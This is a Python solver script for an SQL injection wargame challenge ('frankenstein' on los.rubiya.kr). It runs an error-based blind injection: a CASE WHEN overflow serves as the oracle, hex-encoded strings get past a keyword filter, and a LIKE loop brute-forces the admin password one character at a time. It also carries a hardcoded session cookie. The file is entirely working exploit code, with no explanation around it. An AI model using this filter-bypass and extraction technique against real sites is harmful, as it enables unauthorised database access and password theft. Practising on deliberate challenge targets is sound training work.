import requests
import string

url = "https://los.rubiya.kr/chall/frankenstein_b5bab23e64777e1756174ad33f14b5db.php"

def req(pw='a'):
    res = requests.get(url, params={
        'pw': pw
    }, cookies={'PHPSESSID': '0p2p6jhvum0qn6lsk0gfek33qa'})
    return res.text

def leak(payload):
    resp = req(f"' and 0 or id='admin' and case when {payload} then 1 else 9e307*2 end #")

    return "<br>error" not in resp.lower()

# error based
# blocked: _.()union

def obf(s):
    return f'0x{s.encode().hex()}'

charset = string.digits + string.ascii_lowercase
password = ''

while True:
    for char in charset:
        print("Trying:", char,'|', password)

        match = f'{password}{char}%'

        if leak(f"pw like {obf(match)}"):
            password += char
            break